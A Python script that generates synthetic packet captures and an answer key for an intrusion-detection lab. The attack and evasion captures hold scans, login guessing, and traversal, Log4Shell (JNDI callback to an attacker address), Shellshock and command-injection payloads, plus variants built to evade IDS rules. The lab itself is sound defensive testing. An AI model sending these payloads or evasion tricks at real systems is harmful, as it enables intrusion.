#!/usr/bin/env python3
"""Write the lab's three packet captures and the answer key that goes with them.

The traffic is synthetic, but each TCP conversation is complete (handshake,
sequence numbers, checksums, close). Snort tracks connection state, so web and
login rules never fire on packets that skip the handshake.

ground_truth.json records what each scenario is and when it happens, so
evaluate.py can tell which alerts belong to which scenario.
"""

import json
import os
import socket
import struct
import sys

START = 1796115600  # 2026-12-01 09:00:00 UTC, fixed so every run is identical

SERVER = "192.168.56.10"
ATTACKER = "192.168.56.105"
EVADER = "192.168.56.106"
ECN_SCANNER = "192.168.56.107"
PATIENT_SCANNER = "192.168.56.108"
ALICE = "192.168.56.20"
BOB = "192.168.56.21"
AUTOMATION = "192.168.56.30"
MONITOR = "192.168.56.31"
OFFICE = "192.168.56.40"  # many users behind one address

FIN, SYN, RST, PSH, ACK, URG = 0x01, 0x02, 0x04, 0x08, 0x10, 0x20
ECN = 0xC0  # the two congestion bits, set by some scanners to dodge exact flag matches


# Any of these rules counts as catching the attack. The first rules and the tuned
# rules use different IDs for the same thing, so both are listed.
SCAN = ["122:1", "1:1000001"]
TRAVERSAL = ["119:18", "1:1000020"]
LOG4SHELL = ["1:1000021", "1:1000024", "1:1000025"]
SHELLSHOCK = ["1:1000022", "1:1000026"]


def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    total = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF


def mac(ip):
    return b"\x02\x00" + socket.inet_aton(ip)


class Capture:
    """Collects packets on a simulated clock, then writes a libpcap file."""

    def __init__(self, name, start):
        self.name = name
        self.now = float(start)
        self.packets = []
        self.scenarios = []
        self.ip_id = 0
        self.next_port = 40000

    def wait(self, seconds):
        self.now += seconds

    def port(self):
        self.next_port += 1
        return self.next_port

    def packet(self, src, sport, dst, dport, flags, seq=0, ack=0, payload=b""):
        self.ip_id = (self.ip_id + 1) & 0xFFFF
        s, d = socket.inet_aton(src), socket.inet_aton(dst)

        def tcp(csum):
            return struct.pack("!HHIIBBHHH", sport, dport, seq & 0xFFFFFFFF, ack & 0xFFFFFFFF,
                               5 << 4, flags, 64240, csum, 0)

        pseudo = s + d + struct.pack("!BBH", 0, 6, 20 + len(payload))
        segment = tcp(checksum(pseudo + tcp(0) + payload)) + payload

        def ip(csum):
            return struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(segment), self.ip_id,
                               0x4000, 64, 6, csum, s, d)

        frame = mac(dst) + mac(src) + b"\x08\x00" + ip(checksum(ip(0))) + segment
        self.packets.append((self.now, frame))
        self.now += 0.002

    def probe(self, src, dport, flags=SYN, is_open=False):
        """One scan probe and the server's answer. A SYN scanner resets open ports."""
        sport = self.port()
        self.packet(src, sport, SERVER, dport, flags, seq=1000)
        if is_open and flags & SYN:
            self.packet(SERVER, dport, src, sport, SYN | ACK, seq=9000, ack=1001)
            self.packet(src, sport, SERVER, dport, RST, seq=1001)
        elif not is_open:
            self.packet(SERVER, dport, src, sport, RST | ACK, ack=1001)

    def conversation(self, src, dport, exchange):
        """A full TCP connection. exchange is a list of ("c" or "s", bytes)."""
        sport = self.port()
        c, s = 1000 + sport, 500000 + sport
        self.packet(src, sport, SERVER, dport, SYN, seq=c)
        self.packet(SERVER, dport, src, sport, SYN | ACK, seq=s, ack=c + 1)
        c, s = c + 1, s + 1
        self.packet(src, sport, SERVER, dport, ACK, seq=c, ack=s)
        for side, data in exchange:
            if side == "c":
                self.packet(src, sport, SERVER, dport, PSH | ACK, c, s, data)
                c += len(data)
                self.packet(SERVER, dport, src, sport, ACK, s, c)
            else:
                self.packet(SERVER, dport, src, sport, PSH | ACK, s, c, data)
                s += len(data)
                self.packet(src, sport, SERVER, dport, ACK, c, s)
        self.packet(src, sport, SERVER, dport, FIN | ACK, c, s)
        self.packet(SERVER, dport, src, sport, FIN | ACK, s, c + 1)
        self.packet(src, sport, SERVER, dport, ACK, c + 1, s + 1)

    def scenario(self, rules, scenario_id, name, src, malicious, action):
        begin = self.now
        action()
        self.scenarios.append({
            "id": scenario_id, "name": name, "pcap": self.name, "src": src,
            "malicious": malicious, "expected_rules": rules,
            "start": round(begin, 3), "end": round(self.now, 3),
        })

    def write(self, folder):
        with open(os.path.join(folder, self.name + ".pcap"), "wb") as f:
            f.write(struct.pack("!IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
            for when, frame in self.packets:
                sec = int(when)
                f.write(struct.pack("!IIII", sec, int((when - sec) * 1e6), len(frame), len(frame)))
                f.write(frame)


def request(method, uri, headers=(), body=b"", host=SERVER):
    lines = ["%s %s HTTP/1.1" % (method, uri), "Host: " + host] + list(headers)
    if body:
        lines.append("Content-Length: %d" % len(body))
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body


def response(code, reason, body=b"ok"):
    return ("HTTP/1.1 %d %s\r\nContent-Type: text/html\r\nContent-Length: %d\r\n\r\n"
            % (code, reason, len(body))).encode() + body


def web(cap, src, req, code=200, reason="OK", dport=80):
    cap.conversation(src, dport, [("c", req), ("s", response(code, reason))])


def ssh(cap, src):
    # Everything after the banners is encrypted, so an IDS cannot see whether the login worked.
    cap.conversation(src, 22, [
        ("s", b"SSH-2.0-OpenSSH_9.6\r\n"),
        ("c", b"SSH-2.0-OpenSSH_9.6\r\n"),
        ("c", b"\x00\x00\x00\x2c\x06\x14" + b"\x5a" * 42),
        ("s", b"\x00\x00\x00\x2c\x06\x14" + b"\xa5" * 42),
    ])


def repeat(cap, count, gap, action):
    for i in range(count):
        action(i)
        cap.wait(gap)


def login(password, user="admin"):
    return request("POST", "/login", ["Content-Type: application/x-www-form-urlencoded"],
                   ("user=%s&pass=%s" % (user, password)).encode())


def attack():
    cap, src = Capture("attack", START), ATTACKER
    open_ports = {21, 22, 80}
    ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 389, 443, 445, 465, 514, 587, 631,
             636, 993, 995, 1433, 1521, 2049, 3000, 3306, 3389, 5000, 5432, 5601, 5900, 5985,
             6379, 8000, 8080, 8443, 9000, 9200, 11211, 27017]
    cap.scenario(SCAN, "syn_scan", "SYN scan of 40 ports in 2 seconds", src, True,
                 lambda: [(cap.probe(src, p, SYN, p in open_ports), cap.wait(0.05)) for p in ports])
    cap.wait(5)
    cap.scenario(["1:1000002"], "null_probe", "NULL probe (no TCP flags)", src, True,
                 lambda: cap.probe(src, 81, 0))
    cap.wait(2)
    cap.scenario(["1:1000003"], "xmas_probe", "XMAS probe (FIN+PSH+URG)", src, True,
                 lambda: cap.probe(src, 81, FIN | PSH | URG))
    cap.wait(10)
    cap.scenario(["1:1000010"], "ssh_burst", "12 SSH connections in 10 seconds", src, True,
                 lambda: repeat(cap, 12, 0.8, lambda i: ssh(cap, src)))
    cap.wait(10)
    cap.scenario(["1:1000011"], "ftp_guessing", "15 failed FTP logins", src, True,
                 lambda: cap.conversation(src, 21, [("s", b"220 lab ftp\r\n")] + [
                     step for i in range(15) for step in (
                         ("c", b"USER admin\r\n"), ("s", b"331 Password required\r\n"),
                         ("c", b"PASS guess%d\r\n" % i), ("s", b"530 Login incorrect\r\n"))]))
    cap.wait(10)
    cap.scenario(["1:1000012"], "http_guessing", "15 failed web logins in 8 seconds", src, True,
                 lambda: repeat(cap, 15, 0.5, lambda i: web(cap, src, login("guess%d" % i), 401, "Unauthorized")))
    cap.wait(10)
    cap.scenario(TRAVERSAL, "traversal", "Directory traversal to /etc/passwd", src, True,
                 lambda: web(cap, src, request("GET", "/../../../../etc/passwd"), 404, "Not Found"))
    cap.wait(5)
    cap.scenario(LOG4SHELL, "log4shell", "Log4Shell string in a header", src, True,
                 lambda: web(cap, src, request("GET", "/search", [
                     "X-Api-Version: ${jndi:ldap://%s:1389/a}" % src])))
    cap.wait(5)
    cap.scenario(SHELLSHOCK, "shellshock", "Shellshock string in User-Agent", src, True,
                 lambda: web(cap, src, request("GET", "/cgi-bin/status", [
                     "User-Agent: () { :;}; /usr/bin/id"]), 404, "Not Found"))
    cap.wait(5)
    cap.scenario(["1:1000023"], "command_injection", "URL-encoded /bin/bash in a parameter", src, True,
                 lambda: web(cap, src, request("GET", "/index.php?cmd=%2Fbin%2Fbash%20-c%20id"), 404, "Not Found"))
    return cap


def benign():
    cap = Capture("benign", START + 3600)
    pages = ["/", "/about", "/docs/index.html", "/img/logo.png", "/contact"]
    cap.scenario([], "browsing", "Two users browsing pages", ALICE + "," + BOB, False,
                 lambda: repeat(cap, 10, 1.5, lambda i: web(cap, (ALICE, BOB)[i % 2], request("GET", pages[i % 5]))))
    cap.wait(5)

    def typo():
        for i in range(3):
            web(cap, ALICE, login("typo%d" % i, "alice"), 401, "Unauthorized")
            cap.wait(4)
        web(cap, ALICE, login("right", "alice"))
    cap.scenario([], "typo_login", "User mistypes a password 3 times", ALICE, False, typo)
    cap.wait(5)
    cap.scenario([], "single_ssh", "One normal SSH session", ALICE, False, lambda: ssh(cap, ALICE))
    cap.wait(5)
    cap.scenario([], "automation_ssh", "Automation host opens 12 SSH connections", AUTOMATION, False,
                 lambda: repeat(cap, 12, 1.2, lambda i: ssh(cap, AUTOMATION)))
    cap.wait(5)
    article = b"title=Hardening&body=Attackers send ${jndi:ldap://x} or run /bin/bash. Shellshock looks like () { :;};"
    cap.scenario([], "wiki_article", "User saves a wiki page that quotes attack strings", BOB, False,
                 lambda: web(cap, BOB, request("POST", "/wiki/save", [
                     "Content-Type: application/x-www-form-urlencoded"], article)))
    cap.wait(5)
    cap.scenario([], "inside_link", "Link with ../../ that stays inside the site", BOB, False,
                 lambda: web(cap, BOB, request("GET", "/docs/a/b/../../index.html")))
    cap.wait(5)
    cap.scenario([], "busy_browser", "Browser opens 24 connections at once", ALICE, False,
                 lambda: repeat(cap, 24, 0.05, lambda i: web(cap, ALICE, request("GET", "/img/%d.png" % i))))
    cap.wait(5)
    # Connects and closes, as an uptime check does.
    cap.scenario([], "monitoring", "Monitoring host checks 4 services 5 times", MONITOR, False,
                 lambda: repeat(cap, 20, 0.1, lambda i: cap.conversation(MONITOR, (21, 22, 80, 443)[i % 4], [])))
    cap.wait(5)
    cap.scenario([], "office_logins", "12 users behind one address log in", OFFICE, False,
                 lambda: repeat(cap, 12, 1, lambda i: web(cap, OFFICE, login("right", "user%d" % i), 302, "Found")))
    cap.wait(30)
    cap.scenario([], "login_help", "12 feedback posts to /login-help", OFFICE, False,
                 lambda: repeat(cap, 12, 1, lambda i: web(cap, OFFICE, request("POST", "/login-help/feedback", body=b"useful=yes"))))
    return cap


def evasion():
    cap, src = Capture("evasion", START + 7200), EVADER
    cap.scenario(SCAN, "slow_scan", "SYN scan slowed to 1 port every 3 seconds", src, True,
                 lambda: [(cap.probe(src, p), cap.wait(3)) for p in range(1000, 1020)])
    cap.wait(70)
    cap.scenario(["1:1000010"], "slow_ssh", "SSH guessing slowed to 1 every 12 seconds", src, True,
                 lambda: repeat(cap, 10, 12, lambda i: ssh(cap, src)))
    cap.wait(70)
    cap.scenario(LOG4SHELL, "log4shell_nested", "Log4Shell hidden with a nested lookup", src, True,
                 lambda: web(cap, src, request("GET", "/search", [
                     "X-Api-Version: ${${lower:j}ndi:ldap://%s:1389/a}" % src])))
    cap.wait(70)
    cap.scenario(LOG4SHELL, "log4shell_body", "Log4Shell string sent in a POST body", src, True,
                 lambda: web(cap, src, request("POST", "/api/search", ["Content-Type: application/json"],
                                               b'{"q":"${jndi:ldap://192.168.56.106:1389/a}"}')))
    cap.wait(70)
    cap.scenario(TRAVERSAL, "traversal_double", "Traversal with double URL encoding", src, True,
                 lambda: web(cap, src, request("GET", "/%252e%252e%252f%252e%252e%252fetc/passwd"), 404, "Not Found"))
    one_shot = [
        (LOG4SHELL, "log4shell_uri", "Log4Shell in the URI, URL-encoded",
         request("GET", "/search?q=%24%7Bjndi%3Aldap%3A%2F%2F192.168.56.106%2Fa%7D")),
        (LOG4SHELL, "log4shell_cookie", "Log4Shell in a cookie",
         request("GET", "/", ["Cookie: id=${jndi:ldap://192.168.56.106/a}"])),
        (SHELLSHOCK, "shellshock_cookie", "Shellshock in a cookie",
         request("GET", "/cgi-bin/status", ["Cookie: () { :;}; /usr/bin/id"])),
        (TRAVERSAL, "traversal_param", "Traversal in a parameter",
         request("GET", "/download?file=../../../etc/passwd")),
        (TRAVERSAL, "traversal_padded", "Traversal padded with extra slashes",
         request("GET", "/..//..//..//etc/passwd")),
        (["1:1000023"], "shell_in_body", "/bin/bash sent in a POST body",
         request("POST", "/run", ["Content-Type: application/x-www-form-urlencoded"], b"cmd=/bin/bash -c id")),
    ]
    for rules, scenario_id, name, req in one_shot:
        cap.wait(70)
        cap.scenario(rules, scenario_id, name, src, True, lambda: web(cap, src, req))
    cap.wait(70)
    cap.scenario(["1:1000023"], "odd_port", "Command injection on port 8000", src, True,
                 lambda: web(cap, src, request("GET", "/run?cmd=/bin/bash", host=SERVER + ":8000"), 404, "Not Found", 8000))
    cap.wait(70)
    cap.scenario(["1:1000012"], "guessing_200", "Web login guessing on a page that answers 200", src, True,
                 lambda: repeat(cap, 15, 0.5, lambda i: web(cap, src, login("guess%d" % i))))
    cap.wait(100)
    cap.scenario(SCAN, "ecn_scan", "SYN scan with the ECN bits set", ECN_SCANNER, True,
                 lambda: [(cap.probe(ECN_SCANNER, p, SYN | ECN), cap.wait(0.05)) for p in range(1000, 1040)])
    cap.wait(100)
    cap.scenario(SCAN, "patient_scan", "SYN scan at 1 port every 2 minutes", PATIENT_SCANNER, True,
                 lambda: [(cap.probe(PATIENT_SCANNER, p), cap.wait(120)) for p in range(1000, 1020)])
    return cap


def main():
    folder = sys.argv[1] if len(sys.argv) > 1 else os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "captures")
    os.makedirs(folder, exist_ok=True)
    scenarios = []
    for cap in (attack(), benign(), evasion()):
        cap.write(folder)
        scenarios += cap.scenarios
        print("%-8s %4d packets, %2d scenarios" % (cap.name, len(cap.packets), len(cap.scenarios)))
    with open(os.path.join(folder, "ground_truth.json"), "w") as f:
        json.dump({"server": SERVER, "scenarios": scenarios}, f, indent=2)
        f.write("\n")


if __name__ == "__main__":
    main()
